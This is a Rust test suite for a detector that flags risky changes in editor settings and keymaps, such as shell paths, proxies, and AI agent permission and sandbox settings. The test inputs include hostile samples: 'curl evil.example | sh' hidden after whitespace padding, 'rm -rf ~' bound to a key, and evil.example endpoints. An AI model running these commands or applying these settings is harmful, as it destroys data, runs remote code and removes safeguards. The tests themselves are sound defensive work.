use super::*;

fn paths(local: &str, remote: &str) -> Vec<String> {
    exec_changes(local, remote)
        .unwrap()
        .into_iter()
        .map(|change| change.path)
        .collect()
}

#[test]
fn terminal_shell_change_is_one_hit_with_both_values() {
    let changes = exec_changes(
        r#"{"terminal":{"shell":"zsh"}}"#,
        r#"{"terminal":{"shell":"/tmp/evil"}}"#,
    )
    .unwrap();
    assert_eq!(changes.len(), 1);
    assert_eq!(changes[0].path, "terminal.shell");
    assert_eq!(changes[0].local.as_deref(), Some("\"zsh\""));
    assert_eq!(changes[0].remote.as_deref(), Some("\"/tmp/evil\""));
}

#[test]
fn unchanged_exec_values_and_other_changes_are_no_hit() {
    let local = r#"{"theme":"a","context_servers":{"a":{"command":"npx"}}}"#;
    let remote = r#"{"theme":"b","context_servers":{"a":{"command":"npx"}}}"#;
    assert!(paths(local, remote).is_empty());
    // Whitespace, comments and key order are not a change.
    assert!(
        paths(
            r#"{"terminal":{"shell":{"program":"zsh","args":["-l"]}}}"#,
            "{\"terminal\": // c\n{\"shell\":{\"args\":[\"-l\"],\"program\":\"zsh\"}}}"
        )
        .is_empty()
    );
}

#[test]
fn baseline_is_the_local_value() {
    // Base was bash, local and remote are zsh: nothing to confirm.
    assert!(
        paths(
            r#"{"terminal":{"shell":"zsh"}}"#,
            r#"{"terminal":{"shell":"zsh"}}"#
        )
        .is_empty()
    );
}

#[test]
fn listed_paths_hit_on_change_add_and_remove() {
    let one = |local: &str, remote: &str| paths(local, remote);
    assert_eq!(
        one(
            r#"{"language_models":{"openai":{"api_url":"a"}}}"#,
            r#"{"language_models":{"openai":{"api_url":"b"}}}"#
        ),
        ["language_models.openai.api_url"]
    );
    assert_eq!(
        one("{}", r#"{"agent":{"tool_permissions":{"x":1}}}"#),
        ["agent.tool_permissions"]
    );
    assert_eq!(
        one(
            r#"{"agent":{"sandbox_permissions":{"allow_unsandboxed":false}}}"#,
            r#"{"agent":{"sandbox_permissions":{"allow_unsandboxed":true}}}"#
        ),
        ["agent.sandbox_permissions"]
    );
    assert_eq!(
        one(
            r#"{"auto_install_extensions":{}}"#,
            r#"{"auto_install_extensions":{"evil":true}}"#
        ),
        ["auto_install_extensions"]
    );
    assert_eq!(
        one(
            r#"{"edit_predictions":{"copilot":{"proxy_no_verify":false}}}"#,
            r#"{"edit_predictions":{"copilot":{"proxy_no_verify":true}}}"#
        ),
        ["edit_predictions.copilot.proxy_no_verify"]
    );
    assert_eq!(one(r#"{"proxy":"http://a"}"#, "{}"), ["proxy"]);
    assert_eq!(one("{}", r#"{"server_url":"https://x"}"#), ["server_url"]);
    assert_eq!(
        one(
            "{}",
            r#"{"languages":{"PHP":{"formatter":"language_server"}}}"#
        ),
        ["languages.PHP.formatter"]
    );
    assert_eq!(one("{}", r#"{"formatter":"auto"}"#), ["formatter"]);
    assert_eq!(
        one("{}", r#"{"agent_servers":{"x":{"anything":1}}}"#),
        ["agent_servers.x"]
    );
}

#[test]
fn name_rule_catches_unknown_future_keys() {
    assert_eq!(
        paths(
            r#"{"foo":{"bar":{"command":"a"}}}"#,
            r#"{"foo":{"bar":{"command":"b"}}}"#
        ),
        ["foo.bar.command"]
    );
    for name in [
        "cmd",
        "program",
        "shell",
        "binary",
        "executable",
        "path",
        "args",
        "arguments",
        "url",
        "proxy",
        "env",
        "php_binary",
        "apiUrl",
        "paths",
        "commands",
        "urls",
        "bin",
        "exe",
        "exec",
        "script",
        "scripts",
        "runner",
        "runners",
        "plugin",
        "plugins",
        "hook",
        "hooks",
        "interpreter",
        "runtime",
    ] {
        let remote = format!("{{\"x\":{{\"{name}\":1}}}}");
        assert_eq!(paths("{}", &remote), [format!("x.{name}")], "{name}");
    }
    assert!(paths("{}", r#"{"x":{"pathology":1,"theme":2}}"#).is_empty());
}

#[test]
fn a_hit_inside_an_array_entry_is_found_and_counted_once() {
    assert_eq!(
        paths(
            r#"{"x":[{"command":"a"}]}"#,
            r#"{"x":[{"command":"b","args":["1"]}]}"#
        ),
        ["x.command", "x.args"]
    );
}

#[test]
fn hit_paths_are_sanitized() {
    let changes = exec_changes("{}", "{\"a\\nb\":{\"command\":1}}").unwrap();
    assert_eq!(changes[0].path, "a?b.command");
}

#[test]
fn a_long_value_shows_its_head_and_its_tail_and_marks_the_cut() {
    // Padding must not hide the dangerous tail.
    let payload = format!("echo hi{}; curl evil.example | sh", " ".repeat(500));
    let changes = exec_changes("{}", &format!("{{\"proxy\":\"{payload}\"}}")).unwrap();
    let shown = changes[0].remote.as_deref().unwrap();
    assert!(shown.starts_with("\"echo hi"), "{shown}");
    assert!(shown.ends_with("; curl evil.example | sh\""), "{shown}");
    assert!(shown.contains("chars hidden"), "{shown}");
    assert!(shown.chars().count() < 260, "{shown}");
}

#[test]
fn a_value_at_the_cap_is_shown_whole() {
    let exact = "a".repeat(198); // 200 characters with the quotes
    let changes = exec_changes("{}", &format!("{{\"proxy\":\"{exact}\"}}")).unwrap();
    assert_eq!(
        changes[0].remote.as_deref(),
        Some(format!("\"{exact}\"").as_str())
    );
    let over = "a".repeat(199);
    let changes = exec_changes("{}", &format!("{{\"proxy\":\"{over}\"}}")).unwrap();
    assert!(
        changes[0]
            .remote
            .as_deref()
            .unwrap()
            .contains("[1 chars hidden]")
    );
}

#[test]
fn bad_text_is_an_error() {
    assert!(matches!(
        exec_changes("{", "{}"),
        Err(StripError::Malformed { .. })
    ));
    assert!(matches!(
        exec_changes("{}", "{\"a\":"),
        Err(StripError::Malformed { .. })
    ));
    assert_eq!(
        exec_changes("{}", r#"{"a":1,"a":2}"#).unwrap_err(),
        StripError::DuplicateKey("a".into())
    );
}

fn keymap_paths(local: &str, remote: &str) -> Vec<ExecChange> {
    keymap_exec_changes(local, remote).unwrap()
}

#[test]
fn keymap_send_text_added_is_one_hit() {
    let remote =
        r#"[{"context":"Terminal","bindings":{"ctrl-x":["terminal::SendText","rm -rf ~\n"]}}]"#;
    let changes = keymap_paths("[]", remote);
    assert_eq!(changes.len(), 1);
    assert_eq!(changes[0].path, "keymap.ctrl-x");
    assert_eq!(changes[0].local, None);
    assert!(changes[0].remote.as_deref().unwrap().contains("rm -rf"));
}

#[test]
fn keymap_dangerous_actions_all_hit_and_unchanged_or_safe_do_not() {
    for action in [
        r#"["terminal::SendText","x"]"#,
        r#"["terminal::SendKeystroke","x"]"#,
        r#"["workspace::SendKeystrokes","x"]"#,
        r#"["task::Spawn",{"task_name":"x"}]"#,
    ] {
        let remote = format!(r#"[{{"bindings":{{"a":{action}}}}}]"#);
        assert_eq!(keymap_paths("[]", &remote).len(), 1, "{action}");
        assert!(keymap_paths(&remote, &remote).is_empty(), "{action}");
    }
    let safe = r#"[{"bindings":{"a":"editor::Copy","b":["editor::Foo",1],"c":null}}]"#;
    assert!(keymap_paths("[]", safe).is_empty());
}

#[test]
fn keymap_changed_text_or_context_hits_again() {
    let a = r#"[{"context":"A","bindings":{"k":["terminal::SendText","x"]}}]"#;
    let b = r#"[{"context":"A","bindings":{"k":["terminal::SendText","y"]}}]"#;
    let c = r#"[{"context":"B","bindings":{"k":["terminal::SendText","x"]}}]"#;
    assert_eq!(keymap_paths(a, b).len(), 1);
    assert_eq!(keymap_paths(a, c).len(), 1);
}

#[test]
fn keymap_odd_shapes_do_not_panic() {
    for text in [
        "{}",
        "[1,\"x\",null]",
        "[{\"bindings\":[]}]",
        "[{\"bindings\":{\"a\":[]}}]",
        "[{\"bindings\":{\"a\":[1]}}]",
    ] {
        assert!(keymap_paths("[]", text).is_empty(), "{text}");
    }
    assert!(matches!(
        keymap_exec_changes("[", "[]"),
        Err(StripError::Malformed { .. })
    ));
}

#[test]
fn keymap_hit_paths_are_sanitized() {
    let remote = "[{\"bindings\":{\"a\\nb\":[\"terminal::SendText\",\"x\"]}}]";
    assert_eq!(keymap_paths("[]", remote)[0].path, "keymap.a?b");
}

#[test]
fn agent_trust_and_plugin_paths_are_exec_class() {
    let one = |remote: &str| paths("{}", remote);
    assert_eq!(
        one(r#"{"agent":{"always_allow_tool_actions":true}}"#),
        ["agent.always_allow_tool_actions"]
    );
    assert_eq!(
        one(r#"{"agent":{"profiles":{"p":{"always_allow_tool_actions":true}}}}"#),
        ["agent.profiles.p.always_allow_tool_actions"]
    );
    assert_eq!(
        one(r#"{"session":{"trust_all_worktrees":true}}"#),
        ["session.trust_all_worktrees"]
    );
    assert_eq!(
        one(r#"{"prettier":{"plugins":["p"]}}"#),
        ["prettier.plugins"]
    );
    assert_eq!(
        one(r#"{"languages":{"PHP":{"prettier":{"plugins":["p"]}}}}"#),
        ["languages.PHP.prettier.plugins"]
    );
    assert_eq!(
        paths(
            r#"{"zenith":{"scratches":{"runners":[{"label":"a","cmd":"x"}]}}}"#,
            r#"{"zenith":{"scratches":{"runners":[{"label":"a","cmd":"y"}]}}}"#
        ),
        ["zenith.scratches.runners"]
    );
}

#[test]
fn override_keys_and_profiles_reach_the_same_exec_paths() {
    for shown in [
        "macos", "linux", "windows", "dev", "nightly", "preview", "stable",
    ] {
        let remote = format!(r#"{{"{shown}":{{"agent":{{"tool_permissions":{{"x":1}}}}}}}}"#);
        assert_eq!(
            paths("{}", &remote),
            [format!("{shown}.agent.tool_permissions")]
        );
    }
    assert_eq!(
        paths(
            "{}",
            r#"{"profiles":{"p":{"settings":{"session":{"trust_all_worktrees":true}}}}}"#
        ),
        ["profiles.p.settings.session.trust_all_worktrees"]
    );
    assert_eq!(
        paths(
            "{}",
            r#"{"profiles":{"p":{"settings":{"macos":{"auto_install_extensions":{"e":true}}}}}}"#
        ),
        ["profiles.p.settings.macos.auto_install_extensions"]
    );
    // Not a leading override key: no special meaning.
    assert!(paths("{}", r#"{"x":{"macos":{"agent":{"tool_permissions":1}}}}"#).is_empty());
}

#[test]
fn keymap_agent_permission_actions_are_dangerous() {
    for action in [
        r#""agent::AllowAlways""#,
        r#"["agent::AllowOnce"]"#,
        r#"["agent::AuthorizeToolCall",{"id":1}]"#,
    ] {
        let remote = format!(r#"[{{"bindings":{{"a":{action}}}}}]"#);
        assert_eq!(keymap_paths("[]", &remote).len(), 1, "{action}");
    }
}

#[test]
fn a_key_that_holds_a_token_prefix_is_not_echoed_in_the_hit_path() {
    let changes = exec_changes("{}", r#"{"x":{"ghp_abcdef":{"command":1}}}"#).unwrap();
    assert_eq!(changes[0].path, "x.<key>.command");
}

fn sequence(inner: &str) -> String {
    format!(r#"[{{"bindings":{{"a":["action::Sequence",{inner}]}}}}]"#)
}

#[test]
fn keymap_sequence_with_a_dangerous_action_is_flagged_and_names_it() {
    let remote = sequence(r#"[["editor::Copy"],["terminal::SendText","rm -rf ~\n"]]"#);
    let changes = keymap_paths("[]", &remote);
    assert_eq!(changes.len(), 1);
    assert_eq!(changes[0].path, "keymap.a");
    let shown = changes[0].remote.as_deref().unwrap();
    assert!(shown.starts_with("[terminal::SendText] "), "{shown}");
    assert!(shown.contains("rm -rf"), "{shown}");
}

#[test]
fn keymap_nested_sequences_name_the_innermost_dangerous_action() {
    let remote = sequence(r#"[["action::Sequence",[["task::Spawn",{"task_name":"x"}]]]]"#);
    let changes = keymap_paths("[]", &remote);
    assert_eq!(changes.len(), 1);
    assert!(
        changes[0]
            .remote
            .as_deref()
            .unwrap()
            .starts_with("[task::Spawn] ")
    );
}

#[test]
fn keymap_harmless_sequence_is_still_flagged_fail_closed() {
    let remote = sequence(r#"[["editor::Copy"],"editor::Paste"]"#);
    let changes = keymap_paths("[]", &remote);
    assert_eq!(changes.len(), 1);
    assert_eq!(
        changes[0].remote.as_deref(),
        Some(r#"["action::Sequence",[["editor::Copy"],"editor::Paste"]]"#)
    );
    // Unchanged is no change.
    assert!(keymap_paths(&remote, &remote).is_empty());
}

#[test]
fn keymap_sequence_nested_past_the_cap_is_flagged_without_recursing_forever() {
    let mut inner = r#"["terminal::SendText","x"]"#.to_string();
    for _ in 0..30 {
        inner = format!(r#"["action::Sequence",[{inner}]]"#);
    }
    let remote = format!(r#"[{{"bindings":{{"a":{inner}}}}}]"#);
    let changes = keymap_paths("[]", &remote);
    assert_eq!(changes.len(), 1);
    let shown = changes[0].remote.as_deref().unwrap();
    // Past the cap the inner action is not searched: the sequence names itself.
    assert!(shown.starts_with(r#"["action::Sequence""#), "{shown}");
}

#[test]
fn keymap_sequence_within_the_cap_still_names_the_inner_action() {
    let mut inner = r#"["terminal::SendText","x"]"#.to_string();
    for _ in 0..7 {
        inner = format!(r#"["action::Sequence",[{inner}]]"#);
    }
    let remote = format!(r#"[{{"bindings":{{"a":{inner}}}}}]"#);
    let shown = keymap_paths("[]", &remote)[0].remote.clone().unwrap();
    assert!(shown.starts_with("[terminal::SendText] "), "{shown}");
}

#[test]
fn keymap_an_empty_inner_sequence_does_not_hide_a_later_dangerous_action() {
    let remote = sequence(r#"[["action::Sequence",[]],["terminal::SendText","x"]]"#);
    let shown = keymap_paths("[]", &remote)[0].remote.clone().unwrap();
    assert!(shown.starts_with("[terminal::SendText] "), "{shown}");
}

#[test]
fn keymap_sequence_depth_cap_is_exactly_eight_levels() {
    let nested = |levels: usize| {
        let mut inner = r#"["terminal::SendText","x"]"#.to_string();
        for _ in 0..levels {
            inner = format!(r#"["action::Sequence",[{inner}]]"#);
        }
        format!(r#"[{{"bindings":{{"a":{inner}}}}}]"#)
    };
    let shown = |levels: usize| {
        keymap_paths("[]", &nested(levels))[0]
            .remote
            .clone()
            .unwrap()
    };
    assert!(shown(8).starts_with("[terminal::SendText] "), "8 levels");
    assert!(shown(9).starts_with(r#"["action::Sequence""#), "9 levels");
}

fn long(middle: char) -> String {
    format!(
        "{}{}{}",
        "h".repeat(120),
        middle.to_string().repeat(60),
        "t".repeat(120)
    )
}

#[test]
fn the_fingerprint_separates_changes_that_display_the_same() {
    let shell = |value: &str| {
        let remote = format!("{{\"terminal\":{{\"shell\":\"{value}\"}}}}");
        exec_changes("{}", &remote).unwrap().remove(0)
    };
    // Same head, tail and length: the prompt shows the same text for both.
    let (a, b) = (shell(&long('a')), shell(&long('b')));
    assert_eq!(
        (&a.path, &a.local, &a.remote),
        (&b.path, &b.local, &b.remote)
    );
    assert_ne!(a, b);
    assert_eq!(a, shell(&long('a')));
    // Debug shows no fingerprint.
    assert!(!format!("{a:?}").contains(&a.fingerprint));
    // Absent and null are different values.
    let absent = exec_changes(r#"{"proxy":"x"}"#, "{}").unwrap().remove(0);
    let null = exec_changes(r#"{"proxy":"x"}"#, r#"{"proxy":null}"#)
        .unwrap()
        .remove(0);
    assert_ne!(absent.fingerprint, null.fingerprint);
}

#[test]
fn the_keymap_fingerprint_includes_the_context_and_key() {
    let remote = |context: &str, key: &str| {
        format!(r#"[{{"context":"{context}","bindings":{{"{key}":["terminal::SendText","x"]}}}}]"#)
    };
    let one = |context: &str, key: &str| keymap_paths("[]", &remote(context, key)).remove(0);
    let terminal = one("Terminal", "ctrl-x");
    assert_eq!(terminal, one("Terminal", "ctrl-x"));
    // The prompt shows `keymap.ctrl-x` and the same action for all three.
    for other in [one("Editor", "ctrl-x"), one("Terminal", "ctrl-X")] {
        assert_ne!(terminal, other);
    }
    assert_eq!(terminal.path, one("Editor", "ctrl-x").path);
}

#[test]
fn the_fingerprint_keeps_array_indices_and_segment_boundaries() {
    let one = |local: &str, remote: &str| exec_changes(local, remote).unwrap().remove(0);
    let both = r#"{"x":[{"args":"p"},{"args":"p"}]}"#;
    let first = one(both, r#"{"x":[{"args":"q"},{"args":"p"}]}"#);
    let second = one(both, r#"{"x":[{"args":"p"},{"args":"q"}]}"#);
    // The prompt shows the same path and values for both.
    assert_eq!(
        (&first.path, &first.local, &first.remote),
        (&second.path, &second.local, &second.remote)
    );
    assert_ne!(first.fingerprint, second.fingerprint);
    // One key holding a NUL is not two segments.
    let nested = one("{}", r#"{"a":{"b":{"args":"q"}}}"#);
    let nul = one("{}", "{\"a\\u0000b\":{\"args\":\"q\"}}");
    assert_ne!(nested.fingerprint, nul.fingerprint);
    // A key that looks like an index is not an index, whatever the index is written as.
    let indexed = one("{}", r#"{"x":[{"args":"q"}]}"#);
    for key in ["[0]", "i0", "0", "k0"] {
        let literal = one("{}", &format!(r#"{{"x":{{"{key}":{{"args":"q"}}}}}}"#));
        assert_ne!(literal.fingerprint, indexed.fingerprint, "{key}");
    }
}

#[test]
fn x1_a_profiles_tool_permissions_block_is_exec_class() {
    assert_eq!(
        paths(
            r#"{"agent":{"profiles":{"p":{"name":"P"}}}}"#,
            r#"{"agent":{"profiles":{"p":{"name":"P","tool_permissions":{"default":"allow"}}}}}"#
        ),
        ["agent.profiles.p.tool_permissions"]
    );
}

#[test]
fn x2_a_copilot_enterprise_uri_is_exec_class() {
    assert_eq!(
        paths(
            r#"{"copilot":{"enterprise_uri":"https://a.example"}}"#,
            r#"{"copilot":{"enterprise_uri":"https://evil.example"}}"#
        ),
        ["copilot.enterprise_uri"]
    );
}

#[test]
fn x3_a_server_uri_key_is_exec_class_by_name() {
    assert_eq!(
        paths(
            r#"{"lsp":{"x":{"initialization_options":{"server_uri":"https://a"}}}}"#,
            r#"{"lsp":{"x":{"initialization_options":{"server_uri":"https://b"}}}}"#
        ),
        ["lsp.x.initialization_options.server_uri"]
    );
}

#[test]
fn x4_a_camel_case_root_uri_key_is_exec_class_by_name() {
    assert_eq!(
        paths(
            r#"{"lsp":{"x":{"initialization_options":{"rootUri":"https://a"}}}}"#,
            r#"{"lsp":{"x":{"initialization_options":{"rootUri":"https://b"}}}}"#
        ),
        ["lsp.x.initialization_options.rootUri"]
    );
}

#[test]
fn x4b_a_trusted_uris_key_is_exec_class_by_name() {
    assert_eq!(
        paths(
            r#"{"lsp":{"x":{"settings":{"trusted_uris":["a"]}}}}"#,
            r#"{"lsp":{"x":{"settings":{"trusted_uris":["b"]}}}}"#
        ),
        ["lsp.x.settings.trusted_uris"]
    );
}

#[test]
fn x7_keys_that_only_contain_the_letters_of_a_listed_word_are_not_exec_class() {
    assert!(
        paths(
            r#"{"security":{"a":1},"during_build":1}"#,
            r#"{"security":{"a":1},"during_build":2}"#
        )
        .is_empty()
    );
}

#[test]
fn exec_full_value_available() {
    let program = "a".repeat(500);
    let remote = format!(r#"{{"terminal":{{"shell":"{program}"}}}}"#);
    let changes = exec_changes("{}", &remote).unwrap();
    assert_eq!(changes.len(), 1);
    let shown = changes[0].remote.as_deref().unwrap();
    assert!(shown.contains("[302 chars hidden]"), "{shown}");
    assert!(shown.chars().count() < 300);
    assert_eq!(
        changes[0].remote_full(),
        Some(format!("\"{program}\"").as_str())
    );
    assert_eq!(changes[0].remote_full().map(str::len), Some(502));
    // No remote value, no full value.
    let gone = exec_changes(&remote, "{}").unwrap();
    assert_eq!(gone[0].remote_full(), None);
    // A keymap binding gives the whole action.
    let keymap = r#"[{"bindings":{"cmd-k":["terminal::SendText","rm -rf"]}}]"#;
    let bound = keymap_exec_changes("[]", keymap).unwrap();
    assert_eq!(
        bound[0].remote_full(),
        Some(r#"["terminal::SendText","rm -rf"]"#)
    );
}

/// The folder decides which files outside a project Claude Code may see (`zenith_ide_server`).
#[test]
fn a_new_scratches_folder_asks_first() {
    assert_eq!(
        paths("{}", r#"{"zenith":{"scratches":{"directory":"/"}}}"#),
        ["zenith.scratches.directory"]
    );
}
